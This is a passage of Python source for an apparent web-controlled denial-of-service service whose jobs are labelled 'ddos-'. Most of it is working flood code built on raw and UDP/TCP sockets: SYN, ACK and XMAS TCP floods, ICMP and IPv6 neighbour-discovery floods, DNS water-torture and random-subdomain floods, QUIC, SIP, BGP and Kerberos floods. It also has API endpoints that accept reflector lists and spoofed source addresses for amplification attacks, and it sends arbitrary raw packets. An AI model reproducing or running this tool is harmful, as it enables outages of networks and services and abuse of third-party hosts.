            banner = _opt(j, "protocol", "banner", "") or {"smtp_handshake_flood": "EHLO flood.test\r\n", "redis_handshake_flood": "*1\r\n$4\r\nPING\r\n"}.get(m, "")
            if banner: n = s.send(banner.encode()); frames += 1; nbytes += n
            hold = min(float(j["ends"] - time.time()), float(_opt(j, "protocol", "hold_seconds", _opt(j, "tcp", "hold_seconds", 5))))
            time.sleep(max(0.05, hold)); s.close(); ok += 1
        elif m == "http3_initial_flood":
            host, port, _ = _resolve_host(target); s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); dcid = secrets.token_bytes(8); scid = secrets.token_bytes(8)
            sz = min(1452, max(64, int(_opt(j, "quic", "packet_size", 1200))))
            pkt = bytes([0xc3, 0, 0, 0, 1, len(dcid)]) + dcid + bytes([len(scid)]) + scid + bytes([0, 0x44, 0xb0]) + secrets.token_bytes(sz)
            n = s.sendto(pkt, (host, port)); s.close(); sent += 1; ok += 1; packets += 1; nbytes += n
        elif m == "raw_packet_flood":
            host, port, _ = _resolve_host(target); hx = str(_opt(j, "raw", "packet_hex", "") or ""); b64 = str(_opt(j, "raw", "packet_base64", "") or "")
            payload = bytes.fromhex(hx.replace(" ", "")) if hx else base64.b64decode(b64)
            if len(payload) < 20 or len(payload) > 65535 or payload[0] >> 4 != 4: raise ValueError("invalid IPv4 packet template")
            s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW); s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
            n = s.sendto(payload, (host, 0)); s.close(); sent += 1; ok += 1; packets += 1; nbytes += n
        elif m == "ipv6_dhcpv6_flood":
            host, port, _ = _resolve_host(target, 547); s = socket.socket(socket.AF_INET6, socket.SOCK_DGRAM); p = bytearray(32); p[0] = min(255, max(1, int(_opt(j, "dhcpv6", "msg_type", 1)))); p[1] = 0; p[2] = 1; p[3] = 0; p[4:28] = secrets.token_bytes(24)
            n = s.sendto(bytes(p), (host, port)); s.close(); sent += 1; ok += 1; packets += 1; nbytes += n
        elif m == "ipv6_icmp_flood" or m == "ipv6_nd_flood" or m == "ipv6_rs_flood" or m == "ipv6_mld_flood" or m == "ipv6_ra_flood":
            host, port, _ = _resolve_host(target); s = socket.socket(socket.AF_INET6, socket.SOCK_RAW, socket.IPPROTO_ICMPV6)
            sz = min(1400, max(8, int(_opt(j, "ipv6", "payload_size", 32)))); p = bytearray(sz); p[0] = 135 if m == "ipv6_nd_flood" else (133 if m == "ipv6_rs_flood" else (134 if m == "ipv6_ra_flood" else (130 if m == "ipv6_mld_flood" else 128)))
            if m == "ipv6_nd_flood":
                if len(p) < 32: p = bytearray(32)
                p[8:24] = socket.inet_pton(socket.AF_INET6, str(_opt(j, "ipv6", "target_addr", host)))
            p[4:6] = (int(time.time() * 1000) & 0xffff).to_bytes(2, "big")
            u = socket.socket(socket.AF_INET6, socket.SOCK_DGRAM); u.connect((host, port)); src = socket.inet_pton(socket.AF_INET6, u.getsockname()[0]); u.close(); dst = socket.inet_pton(socket.AF_INET6, host)
            pseudo = src + dst + len(p).to_bytes(4, "big") + b"\x00\x00\x00\x3a"; p[2:4] = _icmp_checksum(pseudo + bytes(p)).to_bytes(2, "big")
            n = s.sendto(bytes(p), (host, 0)); s.close(); sent += 1; ok += 1; packets += 1; nbytes += n
        elif m in ("gre_flood", "esp_flood"):
            host, port, _ = _resolve_host(target); pr = socket.IPPROTO_GRE if m == "gre_flood" else socket.IPPROTO_ESP; s = socket.socket(socket.AF_INET, socket.SOCK_RAW, pr)
            sz = min(1400, max(4, int(_opt(j, "gre" if m == "gre_flood" else "esp", "payload_size", 64)))); p = bytearray(sz)
            if m == "gre_flood": p[2:4] = b"\x08\x00"
            else: p[:] = secrets.token_bytes(sz)
            n = s.sendto(bytes(p), (host, 0)); s.close(); sent += 1; ok += 1; packets += 1; nbytes += n
        elif m in ("tcp_syn_flood", "tcp_ack_flood", "tcp_rst_flood", "tcp_fin_flood", "tcp_null_flood", "tcp_xmas_flood"):
            host, port, _ = _resolve_host(target); s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
            src = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); src.connect((host, port)); srcip = src.getsockname()[0]; src.close()
            flags = {"tcp_syn_flood": 0x02, "tcp_ack_flood": 0x10, "tcp_rst_flood": 0x04, "tcp_fin_flood": 0x01, "tcp_null_flood": 0x00, "tcp_xmas_flood": 0x29}[m]
            seg = bytearray(20); seg[0:2] = (10000 + int(time.time_ns()) % 50000).to_bytes(2, "big"); seg[2:4] = port.to_bytes(2, "big"); seg[4:8] = (int(time.time_ns()) & 0xffffffff).to_bytes(4, "big"); seg[12] = 0x50; seg[13] = flags; seg[14:16] = (65535).to_bytes(2, "big")
            pseudo = socket.inet_aton(srcip) + socket.inet_aton(host) + b"\x00\x06" + len(seg).to_bytes(2, "big"); seg[16:18] = _icmp_checksum(bytes(pseudo) + bytes(seg)).to_bytes(2, "big")
            n = s.sendto(bytes(seg), (host, port)); s.close(); sent += 1; ok += 1; packets += 1; nbytes += n
        elif m == "quic_version_negotiation_flood":
            host, port, _ = _resolve_host(target); s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); dcid = secrets.token_bytes(8); scid = secrets.token_bytes(8)
            pkt = bytes([0x80, 0, 0, 0, 0, len(dcid)]) + dcid + bytes([len(scid)]) + scid + bytes([0, 0, 0, 1, 0x6b, 0x33, 0x43, 0xcf])
            n = s.sendto(pkt, (host, port)); s.close(); sent += 1; ok += 1; packets += 1; nbytes += n
        elif m in ("icmp_flood", "icmp_big_packet", "icmp_type3_flood", "icmp_frag_needed_flood", "icmp_time_exceeded_flood"):
            host, _, _ = _resolve_host(target); s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
            default_sz = 1400 if m == "icmp_big_packet" else (64 if m == "icmp_type3_flood" else 32)
            sz = min(1400, max(8, int(_opt(j, "udp", "payload_size", default_sz)))); p = bytearray(sz)
            p[0] = 3 if m in ("icmp_type3_flood", "icmp_frag_needed_flood") else (11 if m == "icmp_time_exceeded_flood" else 8)
            p[1] = 4 if m == "icmp_frag_needed_flood" else (3 if m == "icmp_type3_flood" else 0)
            p[4:6] = (int(time.time() * 1000) & 0xffff).to_bytes(2, "big"); p[8:min(sz,18)] = b"RainCough"
            p[2:4] = _icmp_checksum(bytes(p)).to_bytes(2, "big"); n = s.sendto(bytes(p), (host, 0)); s.close(); sent += 1; ok += 1; packets += 1; nbytes += n
        elif m in ("sip_options_flood", "sip_invite_flood", "radius_flood"):
            host, port, _ = _resolve_host(target); s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(2)
            if m in ("sip_options_flood", "sip_invite_flood"):
                verb = "INVITE" if m == "sip_invite_flood" else "OPTIONS"
                payload = ("%s sip:%s SIP/2.0\r\nVia: SIP/2.0/UDP 127.0.0.1:5060;branch=z9hG4bK\r\nCall-ID: flood@local\r\nCSeq: 1 %s\r\nContent-Length: 0\r\n\r\n" % (verb, target, verb)).encode()
            else:
                u = str(_opt(j, "protocol", "username", "flood"))[:20].encode(); payload = bytes([1, int(time.time_ns()) & 255, 0, 32]) + b"\x00" * 16 + bytes([1, 2 + len(u)]) + u
            n = s.sendto(payload, (host, port)); s.close(); sent += 1; ok += 1; packets += 1; nbytes += n
        elif m == "ike_isakmp_flood":
            host, port, _ = _resolve_host(target); s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); p = bytearray(28); p[8:24] = secrets.token_bytes(16); p[16] = 1; p[18] = 2; p[24:28] = (28).to_bytes(4, "big"); n = s.sendto(bytes(p), (host, port)); s.close(); sent += 1; ok += 1; packets += 1; nbytes += n
        elif m == "bgp_session_exhaust":
            host, port, _ = _resolve_host(target); s = socket.create_connection((host, port), timeout=3); p = bytearray(29); p[0:16] = b"\xff" * 16; p[16] = 19; p[18] = 4; p[20:22] = (4).to_bytes(2, "big"); p[22:24] = (65000).to_bytes(2, "big"); n = s.send(bytes(p))
            time.sleep(max(0.05, min(float(j["ends"] - time.time()), float(_opt(j, "protocol", "hold_seconds", 10))))); s.close(); sent += 1; ok += 1; conns += 1; nbytes += n
        elif m == "diameter_flood":
            host, port, _ = _resolve_host(target); s = socket.create_connection((host, port), timeout=3)
            p = bytearray(20); p[0] = 1; p[4:8] = (time.time_ns() & 0xffffffff).to_bytes(4, "big"); p[12:16] = (257).to_bytes(4, "big"); n = s.send(bytes(p)); s.close(); sent += 1; ok += 1; packets += 1; nbytes += n
        elif m == "kerberos_asreq_flood":
            host, port, _ = _resolve_host(target); s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); p = b"\x6a\x00\x20" + secrets.token_bytes(29); n = s.sendto(p, (host, port)); s.close(); sent += 1; ok += 1; packets += 1; nbytes += n
        elif m == "amqp_open_flood":
            host, port, _ = _resolve_host(target); s = socket.create_connection((host, port), timeout=3); n = s.send(b"AMQP\x00\x00\x09\x01")
            time.sleep(max(0.05, min(float(j["ends"] - time.time()), float(_opt(j, "protocol", "hold_seconds", 20))))); s.close(); sent += 1; ok += 1; conns += 1; nbytes += 8
        elif m == "rtsp_describe_flood":
            host, port, _ = _resolve_host(target); s = socket.create_connection((host, port), timeout=3)
            u = str(_opt(j, "protocol", "url", "rtsp://%s/" % target)); n = s.send(("DESCRIBE %s RTSP/1.0\r\nCSeq: 1\r\n\r\n" % u).encode()); s.close(); sent += 1; ok += 1; nbytes += n
        elif m in ("udp_flood", "udp_big_packet", "udp_raw", "udp_keepalive_exhaust"):
            host, port, _ = _resolve_host(target); s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(2)
            if m == "udp_big_packet": body = b"x" * min(1472, max(1, int(_opt(j, "udp", "payload_size", 1400))))
            if m == "udp_raw":
                hs = _opt(j, "udp", "payloads_hex", []) or []
                if hs: body = bytes.fromhex(hs[int(time.time_ns()) % len(hs)])
            if not body: body = b"x" * 64
            n = s.sendto(body, (host, port)); s.close(); sent += 1; ok += 1; packets += 1; nbytes += n
        elif m.startswith("dns_"):
            host, port, _ = _resolve_host(target); s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(2)
            q = _opt(j, "dns", "qname", "") or _opt(j, "dns", "base_domain", "example.com")
            if m in ("dns_nxdomain_flood", "dns_random_subdomain"):
                q = secrets.token_hex(4) + "." + q
            if m == "dns_water_torture":
                q = ".".join(secrets.token_hex(6) for _ in range(min(16, max(1, int(_opt(j, "dns", "labels", 3)))))) + "." + q
            p = _dns_query(q, _opt(j, "dns", "qtype", "A")); n = s.sendto(p, (host, port)); s.close(); sent += 1; ok += 1; packets += 1; nbytes += n
        else:
            err += 1
    except Exception:
        err += 1
    j["sent"] += sent; j["ok"] += ok; j["err"] += err; j["bytes"] += nbytes; j["packets"] = j.get("packets", 0) + packets
    j["frames"] = j.get("frames", 0) + frames; j["conns_opened"] = j.get("conns_opened", 0) + conns; j["hs"] = j.get("hs", 0) + hs
    j["hs_ok"] = j.get("hs_ok", 0) + (1 if hs else 0) - hse; j["hs_err"] = j.get("hs_err", 0) + hse


def _run(j):
    stop = j["stop_event"]; interval = (j["concurrency"] / j["rate_pps"]) if j["rate_pps"] > 0 else 0
    def worker():
        j["active"] += 1
        try:
            while not stop.is_set() and time.time() < j["ends"]:
                t0 = time.time(); _one(j, j["payload"])
                if interval > 0:
                    left = interval - (time.time() - t0)
                    if left > 0: stop.wait(left)
        finally:
            j["active"] -= 1
    threads = [threading.Thread(target=worker, daemon=True) for _ in range(j["concurrency"])]
    for t in threads: t.start()
    for t in threads: t.join()
    with _lock:
        if j["state"] == "stopping": j["state"] = "stopped"
        elif j["state"] == "running": j["state"] = "completed"
        j["ended"] = time.time()


@router.get("/capabilities")
def capabilities():
    caps = _runtime_caps()
    methods = [r[0] for r in _SPEC_ROWS if _method_available(r, caps)]
    specs = [m for m in METHOD_SPECS if (m["id"] in methods)]
    unavailable = [{"id": r[0], "reason": _unavailable_reason(r, caps)} for r in _SPEC_ROWS if r[0] not in methods]
    return {"ok": True, "methods": methods, "method_specs": specs, "unavailable_methods": unavailable,
            "caps": caps, "maxConcurrency": MAX_CONCURRENCY, "maxDurationSec": MAX_DURATION,
            "maxJobs": MAX_JOBS, "currentJobs": _active()}


@router.get("/jobs")
def list_jobs():
    with _lock: return {"ok": True, "jobs": [_status(j) for j in list(_jobs.values())[-50:]]}


@router.post("/jobs")
def start_job(req: dict):
    method = str(req.get("method", "")).lower()
    if method not in META: raise HTTPException(400, "unsupported method")
    caps = _runtime_caps()
    if not _method_available(META[method], caps): raise HTTPException(403, _unavailable_reason(META[method], caps))
    target = str(req.get("target", "")).strip()
    try:
        dur = int(req.get("duration_sec") or 0); conc = int(req.get("concurrency") or 0); rate = int(req.get("rate_pps") or 0); size = int(req.get("payload_size") or 0)
    except Exception: raise HTTPException(400, "invalid numeric field")
    if dur <= 0 or conc <= 0 or rate < 0 or size < 0 or size > 65507: raise HTTPException(400, "invalid limits")
    kind = META[method][3]
    if kind == "url":
        u = urllib.parse.urlparse(target)
        if u.scheme not in ("http", "https") or not u.netloc: raise HTTPException(400, "target must be http(s) URL")
    else:
        try:
            host, port = target.rsplit(":", 1); port = int(port)
            if not host or not (1 <= port <= 65535): raise ValueError()
        except Exception: raise HTTPException(400, "target must be host:port")
    dur = min(dur, MAX_DURATION); conc = min(conc, MAX_CONCURRENCY)
    options = req.get("options") or {}
    reflectors = req.get("reflectors") or []
    spoof_source = str(req.get("spoof_source") or "")
    spoof_range = str(req.get("spoof_range") or "")
    vectors = req.get("vectors") or []
    if method == "reflection_multi":
        try:
            checked = {"method": method, "options": options, "reflectors": reflectors, "vectors": vectors,
                       "spoof_source": spoof_source, "spoof_range": spoof_range}
            _validate_reflection_multi(checked)
            reflectors = checked["reflectors"]; vectors = checked["vectors"]
            spoof_source = checked["spoof_source"]; spoof_range = checked["spoof_range"]
        except (TypeError, ValueError) as exc:
            raise HTTPException(400, "invalid reflection_multi request: %s" % exc)
    if method in _AMP_METHODS:
        try:
            checked = {"method": method, "options": options, "reflectors": reflectors,
                       "spoof_source": spoof_source, "spoof_range": spoof_range}
            _validate_amplification(checked)
            reflectors = checked["reflectors"]
            spoof_source = checked["spoof_source"]; spoof_range = checked["spoof_range"]
        except (TypeError, ValueError) as exc:
            raise HTTPException(400, "invalid amplification request: %s" % exc)
    if method in _L2_METHODS:
        try:
            _validate_l2({"method": method, "target": target, "options": options})
        except (TypeError, ValueError) as exc:
            raise HTTPException(400, "invalid L2 request: %s" % exc)
    if method in _IPV6_FULL_METHODS:
        try:
            _validate_ipv6({"method": method, "target": target, "options": options})
        except (TypeError, ValueError) as exc:
            raise HTTPException(400, "invalid IPv6 request: %s" % exc)
    if method in _IPV4_FRAG_METHODS:
        try:
            _validate_ipv4_frag({"method": method, "target": target, "options": options})
        except (TypeError, ValueError) as exc:
            raise HTTPException(400, "invalid IPv4 fragment request: %s" % exc)
    if method in _ADVANCED_RAW_METHODS:
        try:
            _validate_advanced_raw({"method": method, "target": target, "options": options})
        except (TypeError, ValueError) as exc:
            raise HTTPException(400, "invalid advanced raw request: %s" % exc)
    if method == "ipsec_sa_exhaust":
        try:
            _validate_ipsec({"method": method, "target": target, "options": options})
        except (TypeError, ValueError) as exc:
            raise HTTPException(400, "invalid IPsec request: %s" % exc)
    if method == "tls_renegotiation_flood":
        try:
            _validate_tls_reneg({"method": method, "target": target, "options": options})
        except (TypeError, ValueError) as exc:
            raise HTTPException(400, "invalid TLS renegotiation request: %s" % exc)
    with _lock:
        if sum(1 for j in _jobs.values() if j["state"] in ("running", "stopping", "queued")) >= MAX_JOBS: raise HTTPException(409, "max jobs reached")
        payload = str(req.get("body") or "").encode()
        if size > len(payload): payload += b"x" * (size - len(payload))
        j = {"id": "ddos-" + secrets.token_hex(8), "state": "running", "method": method, "target": target,
             "headers": req.get("headers") or {}, "options": options, "vectors": vectors, "payload": payload,
             "reflectors": reflectors, "spoof_source": spoof_source, "spoof_range": spoof_range,
             "started": time.time(), "ends": time.time() + dur, "concurrency": conc, "rate_pps": rate,
             "sent": 0, "ok": 0, "err": 0, "bytes": 0, "active": 0, "stop_event": threading.Event(), "stop_reason": "", "error": ""}
        _jobs[j["id"]] = j
    threading.Thread(target=_run, args=(j,), daemon=True).start()
    return {"ok": True, "job": _status(j)}


@router.get("/jobs/{jid}")
def get_job(jid: str):
    with _lock: j = _jobs.get(jid)
    if not j: raise HTTPException(404, "job not found")
    return {"ok": True, "job": _status(j)}


@router.post("/jobs/{jid}/stop")
def stop_job(jid: str):
    with _lock: j = _jobs.get(jid)
    if not j: raise HTTPException(404, "job not found")
    j["stop_reason"] = "user_stop"; j["stop_event"].set()
    if j["state"] == "running": j["state"] = "stopping"
    return {"ok": True, "job_id": jid, "state": j["state"], "job": _status(j)}
